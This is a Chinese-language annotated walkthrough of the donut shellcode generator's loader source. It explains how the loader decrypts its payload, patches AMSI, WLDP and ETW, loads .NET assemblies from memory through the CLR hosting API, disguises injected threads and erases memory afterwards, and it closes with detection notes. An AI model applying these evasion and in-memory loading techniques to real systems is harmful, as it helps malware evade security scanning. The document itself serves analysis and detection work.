# donut：壳代码与 CLR 载入——逐段拆解

- 上游位置：`donut/`，<https://github.com/TheWover/donut> 提交 `47758d787209dd1744f58c140102ac91b649df16`，许可 BSD-3-Clause（`donut/LICENSE`，2019 TheWover、Odzhan），取得日期 2026-12-21。
- 对应原文：[上游原文/donut/loader/loader.c](../上游原文/donut/loader/loader.c)（457 行）、[上游原文/donut/loader/inmem_dotnet.c](../上游原文/donut/loader/inmem_dotnet.c)（382 行）、[上游原文/donut/include/donut.h](../上游原文/donut/include/donut.h)（487 行）、[上游原文/donut/loader/loader.h](../上游原文/donut/loader/loader.h)。
- 代码围栏为上游节选，行号指原文行号。本库未编译、未运行。已知缺口：`inmem_pe.c`、`inmem_script.c`、`http_client.c`、`bypass.c`、`peb.c`、`getpc.c` 等 loader 目录下的实现文件本库未归档（`loader.c:381-389` 用 `#include` 引入它们），故本文对 RunPE/脚本宿主/绕过的内部细节只能按 `loader.c` 调用点描述。

## 1. donut 是什么

donut 把 .NET 程序集（PE 的 CLR 头/metadata）、原生 PE、VBScript/JScript 等变成一段**位置无关的 shellcode**。这段 shellcode 内置一个小的加载器实例（`DONUT_INSTANCE`），运行时在自身进程里：解密实例、校验 MAC、解析 API、按需绕过 AMSI/WLDP/ETW、解压并存放到内存，然后交给三种执行方式之一——`RunPE`（原生 PE）、`LoadAssembly`+`RunAssembly`（.NET）、`RunScript`（脚本）。它是“无文件”执行里最常被引用的壳代码生成器之一，也是第 5 节 CLR 注入的代表实现。

## 2. `DONUT_INSTANCE` 的布局（`donut.h:249-416`）

`DONUT_INSTANCE` 是壳代码与被加密的“模块载荷”之间的契约。`donut.h` 在 `api_cnt` 之前的部分是明文（壳代码要先读它），之后标注 “everything from here is encrypted”（`donut.h:349-350` 附近）。关键字段（含偏移关系）：

- `len`（实例总长度）、`key[DONUT_KEY_LEN]`、`iv[DONUT_BLK_LEN]`、`api` 联合（哈希表 `/ 地址表 / API_IMPORT 结构`，`donut.h:260-341`）；
- `exit_opt`（退出方式：`DONUT_OPT_EXIT_THREAD`/`PROCESS`/`BLOCK`）、`entropy`（压缩/生成熵）、`oep`（装饰性入口点）；
- `api_cnt`、`dll_names`（分号分隔的依赖 DLL 名）、`dataname`/`kernelbase`/`amsi`/`clr`/`wldp`/`ntdll`（模块名缓冲）、`cmd_syms`、`exit_api`、`bypass`；
- 绕过相关字段：`wldpQuery`/`wldpIsApproved`/`amsiInit`/`amsiScanBuf`/`amsiScanStr`/`etwEventWrite`/`etwEventUnregister`/`etwRet64`/`etwRet32`；
- 脚本宿主字段：`wscript`/`wscript_exe`、若干 GUID（`xIID_IUnknown`…`xIID_IActiveScriptParse64`）；
- `type`（`DONUT_MODULE_NET_DLL`/`NET_EXE`/`DLL`/`EXE`/`VBS`/`JS` 等）、`server/username/password/http_req`；
- `mod_key`、`mod_len`，以及 `union { PDONUT_MODULE p; DONUT_MODULE x; } module`。

`DONUT_MODULE`（`donut.h:227-246`）是解密后的模块头：`type`、`runtime`、`domain`、`cls`、`method`、`args`、`sig[DONUT_SIG_LEN]`、`mac`、`zlen`（压缩后长度）、`len`（原始长度）、`data[4]`（指向四块可选数据）。`sig`/`mac` 用于校验解压/解密后数据完整性。

## 3. 入口：`DonutLoader`（`loader.c:36-99`）

```c
// 原文：上游原文/donut/loader/loader.c:36-99（节选）
void DonutLoader(PDONUT_INSTANCE inst)
{
    // 【注】壳代码入口。inst 由 getpc.c 之类的定位代码算得（donut.h 中 .sig 标记处）
    if (inst->oep != 0) {
        // 【注】oep 非 0 时：取 CreateThread，起线程执行 MainProc，
        //      然后用 RtlContinue 把当前线程的指令指针改回宿主原始入口点（装饰性返回）
        pCreateThread = xGetProcAddressByHash(inst, CREATE_THREAD_HASH, inst->iv);
        pRtlContinue  = xGetProcAddressByHash(inst, RTL_CONTINUE_HASH, inst->iv);
        pGetThreadContext = ...; pGetCurrentThread = ...;
        // x64: c.Rip = RVA2VA(DWORD64, host, inst->oep); c.Rsp &= ~0xF;
        // x86: c.Eip = ...;                            c.Esp &= ~0x3;
        pRtlContinue(&c, FALSE);   // 【注】让被注入线程“看起来还在正常执行原程序”
    } else {
        MainProc(inst);            // 【注】oep == 0：直接在当前线程跑加载逻辑
    }
}
```

`oep` 的用意是：把壳代码注入到一个线程（如 APC/线程劫持）后，`DonutLoader` 起一个工作线程跑真正的加载，自己再用 `NtContinue` 把原线程的上下文改回宿主的入口点继续运行，减少“线程跑飞”的痕迹。`Rsp`/`Esp` 对齐是 x64 `NtContinue` 后调用函数的前提（x64 调用约定要求 16 字节栈对齐）。

## 4. `MainProc`（`loader.c:101-374`）

### 4.1 解析必要 API 并复制实例（`:101-155`）

```c
// 原文：上游原文/donut/loader/loader.c:101-155（节选）
DWORD MainProc(PDONUT_INSTANCE inst) {
    // 【注】先按 inst->api.hash 经 xGetProcAddressByHash 解析 VirtualAlloc/VirtualFree/RtlExitUserProcess 等
    // 【注】(L118-128)，缺任一必需 API 返回 -1 (L131-136)。
    pv = pVirtualAlloc(NULL, inst->len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);  // 【注】L143
    memcpy(pv, inst, inst->len);                                                   // 【注】L155 复制整份实例到新内存
    inst = (PDONUT_INSTANCE)pv;   // 【注】后续都在副本上操作，避免改到自己所处的只读/可执行页
```

复制一份的理由：壳代码本身通常位于不可写页（注入时是 RX），并且 `DONUT_CLEARMEMORY`/擦除内存需要先清副本再释放原壳代码区域。

### 4.2 解密与 MAC 校验（`:162-182`）

```c
// 原文：上游原文/donut/loader/loader.c:162-182（节选）
if (inst->entropy == DONUT_ENTROPY_DEFAULT) {
    donut_decrypt(&inst->key, &inst->iv, (PDONUT_INSTANCE)inst,
                  inst->len - offsetof(DONUT_INSTANCE, api_cnt)); // 【注】从 api_cnt 起的整个密文区做 AES-CTR 类解密
    if (!maru(inst->sig, inst->iv, inst->mod_key, ...))          // 【注】校验 HMAC/SHA 签名（donut 自带的 maru）
        return -1;                                                // 【注】签名不符直接退出
}
```

即：实例明文头（`len/key/iv/api/entropy/oep`）之外的全部内容都被加密，解密密钥在 `key`/`iv`；签名 `sig` 覆盖密文，用来确认实例没有被修改。`DONUT_ENTROPY_DEFAULT` 表示用 donut 的默认熵（加密的），另有 `DONUT_ENTROPY_NONE`/随机等模式由生成端决定。

### 4.3 重解析 API、加载依赖、绕过、解压（`:185-310`）

```c
// 原文：上游原文/donut/loader/loader.c:185-224（节选）
for (api_cnt = 0; api_cnt < inst->api_cnt; api_cnt++) {
    // 【注】遍历 inst->api 表（现已在解密后的副本里），逐个解析函数地址写入 api.addr[...]。
    // 【注】L205-224：其中 CLRCreateInstance 解析失败可容忍（非 .NET 场景），L217-220 忽略。
    // 【注】L188-201：按 dll_names 中分号分隔的名字用 xGetLibAddress 取模块基址。
}
```

```c
// 原文：上游原文/donut/loader/loader.c:243-261（节选）
if (inst->bypass & DONUT_BYPASS_AMSI) DisableAMSI(inst);      // 【注】patch amsi.dll!AmsiScanBuffer/AmsiInit
if (inst->bypass & DONUT_BYPASS_WLDP) DisableWLDP(inst);      // 【注】patch wldp.dll!WldpQueryDynamicCodeTrust 等
if (inst->bypass & DONUT_BYPASS_ETW)  DisableETW(inst);       // 【注】patch ntdll!EtwEventWrite 返回成功
// 【注】DONUT_BYPASS_ABORT 时任一失败即 return -1。bypass.c 实现本库未归档。
```

```c
// 原文：上游原文/donut/loader/loader.c:264-310（节选：解压模块）
switch (inst->comp_type) {
    case DONUT_COMPRESS_NONE: ...
    case DONUT_COMPRESS_LZNT1:
        RtlDecompressBuffer(COMPRESSION_FORMAT_LZNT1, ...);   // 【注】L290，用 ntdll RtlDecompressBuffer
    case DONUT_COMPRESS_XPRESS: ...
    case DONUT_COMPRESS_APLIB:
        aP_depack(...);                                        // 【注】L304，自带 aPLib 解压
}
```

### 4.4 分派执行（`:314-332`）

```c
// 原文：上游原文/donut/loader/loader.c:314-332（节选）
switch (inst->module.x.type) {
    case DONUT_MODULE_NET_DLL:
    case DONUT_MODULE_NET_EXE:
        if (LoadAssembly(inst, &hm, &ret))     // 【注】inmem_dotnet.c，见第 5 节
            RunAssembly(inst, hm, &ret);       // 【注】.NET DLL 走反射 Invoke，.NET EXE 走 EntryPoint
        break;
    case DONUT_MODULE_DLL:
    case DONUT_MODULE_EXE:
        RunPE(inst, ...);                      // 【注】inmem_pe.c 实现，本库未归档；按需以内存映像运行原生 PE
        break;
    case DONUT_MODULE_VBS:
    case DONUT_MODULE_JS:
        RunScript(inst, ...);                  // 【注】inmem_script.c 实现，本库未归档
        break;
}
```

### 4.5 退出与擦除（`:335-373`）

```c
// 原文：上游原文/donut/loader/loader.c:335-373（节选）
if (inst->exit_opt == DONUT_OPT_EXIT_BLOCK) { forever { pSleep(1000); } } // 【注】L335-340 阻塞壳线程，保持进程存活
erase_memory(inst);                                                       // 【注】L342-373 清零并 VirtualFree 副本（CLEARMEMORY）
if (inst->exit_opt == DONUT_OPT_EXIT_PROCESS)
    pRtlExitUserProcess(0);                                               // 【注】直接退进程，不经过 ExitProcess 钩子
```

`erase_memory` 先 `VirtualProtect` 成可写、清零再释放，用于抹掉 `DONUT_INSTANCE` 副本中的模块字节（含 .NET 程序集/PE 数据）。这属于反取证：内存扫描在之后可能找不到原模块。

## 5. CLR 载入：`inmem_dotnet.c`

### 5.1 `LoadAssembly`（`:32-159`）

```c
// 原文：上游原文/donut/loader/inmem_dotnet.c:32-159（节选）
HRESULT LoadAssembly(PDONUT_INSTANCE inst, HMODULE *phMod, PDONUT_MODULE *pm) {
    pCLRCreateInstance(..., &metaHost);                          // 【注】用 CLRCreateInstance 拿 ICLRMetaHost
    metaHost->lpVtbl->GetRuntime(metaHost, inst->runtime, IID_ICLRRuntimeInfo, &info);   // 【注】按版本串取运行时
    info->lpVtbl->IsLoadable(info, &loadable);                  // 【注】不匹配则尝试回退
    if (FAILED(hr)) { CorBindToRuntimeEx(...); }                 // 【注】L81 回退旧式 CorBindToRuntime（.NET 2/3.5 时代）
    info->lpVtbl->GetInterface(info, CLSID_CorRuntimeHost, IID_ICorRuntimeHost, &host); // 【注】L65
    host->lpVtbl->Start(host);                                   // 【注】L97 启动 CLR
    host->lpVtbl->GetDefaultDomain(host, &domain);               // 【注】L104；失败则 CreateDomain（L113）
    domain->lpVtbl->QueryInterface(domain, IID_AppDomain, &appDomain);   // 【注】L122 取 AppDomain
    SafeArrayCreate(VT_UI1, 1, ...);                             // 【注】L128 建字节数组
    SafeArrayAccessData(...); memcpy(..., mod->data + offset, mod->len); // 【注】L133 拷贝程序集原始字节
    appDomain->lpVtbl->Load_3(appDomain, safeArray, &assembly);  // 【注】L139 等价于 Assembly.Load(byte[])
    // 【注】L148-150：加载后清零 SafeArray 缓冲区与模块数据，减少内存里残留的可读 .NET 字节码
    SafeArrayDestroy(safeArray);                                 // 【注】L153
}
```

这是 CLR 注入的核心：**用 `ICorRuntimeHost` 默认 AppDomain 的 `Load_3(byte[])`** 把内存里的程序集字节加载进来，完全绕过磁盘文件与 `Assembly.LoadFrom` 的路径记录。CLR 的加载事件（`Microsoft-Windows-DotNETRuntime` 的 `Loader/AssemblyLoad` 事件）会记录“未指定路径”的程序集加载，是主要检测点。

### 5.2 `RunAssembly`（`:161-314`）

```c
// 原文：上游原文/donut/loader/inmem_dotnet.c:180-290（节选）
if (inst->module.x.type == DONUT_MODULE_NET_EXE) {
    if (method->lpVtbl->GetType(...)...)                     // 【注】取 entry point 所在 Type
    itf->lpVtbl->GetEntryPoint(itf, &entryPoint);            // 【注】.NET EXE：调用 Assembly.EntryPoint
    // 【注】L180-234：GetParameters / Invoke_3 传参
} else {
    type->lpVtbl->GetType_2(type, ...);                      // 【注】L257 按 inst->cls 取 Type
    type->lpVtbl->InvokeMember_3(type, inst->method, BindingFlags_InvokeMethod | BindingFlags_Static | BindingFlags_Public, ...); // 【注】L290 调静态方法
}
```

对 .NET DLL，donut 调用指定的 `cls::method`（`DONUT_MODULE` 里的 `cls`/`method`/`args` 字符串）；对 .NET EXE，直接调入口点 `Main`。

### 5.3 `FreeAssembly`（`:316-382`）

```c
// 原文：上游原文/donut/loader/inmem_dotnet.c:316-382（节选）
// 【注】依次 Release 各 COM 接口、UnloadDomain(L342)、Stop(L346)，确保 CLR 卸载干净
```

## 6. 检测视角

- **ETW/内存**：`CLRCreateInstance` 从非托管进程调用；`Microsoft-Windows-DotNETRuntime` 的 assembly load 事件源无文件路径；`VirtualAlloc(PAGE_READWRITE)` 后的 `memcpy` 与 `RtlDecompressBuffer`；`amsi.dll`/`wldp.dll`/`ntdll!EtwEventWrite` 的 `.text` 页发生写入（`NtProtectVirtualMemory` + 写）是 AMSI/WLDP/ETW 被 patch 的强信号；`RtlExitUserProcess` 的直接调用绕过 `ExitProcess` 回调。
- **常见误解**：donut 不等于 .NET 专有——它也支持原生 PE 与脚本，原生模块走 `RunPE` 但实现未归档；donut 生成的壳代码不是“无内存痕迹”，`DONUT_INSTANCE` 副本在 `erase_memory` 之前一直可被扫到（`sig` 标记/`MZ` 在 RunPE 场景），发现时机取决于扫描频率。
- **易错点**：`inst->oep` 非 0 时必须给出正确的宿主入口点，否则 `NtContinue` 后线程从错误地址继续；`DONUT_BYPASS_ABORT` 使任一 patch 失败即整体失败；版本串（`inst->runtime`）必须与目标机已安装的 CLR 匹配，`IsLoadable` 失败要回退 `CorBindToRuntime`；x86/x64 壳代码与目标进程位数必须一致。
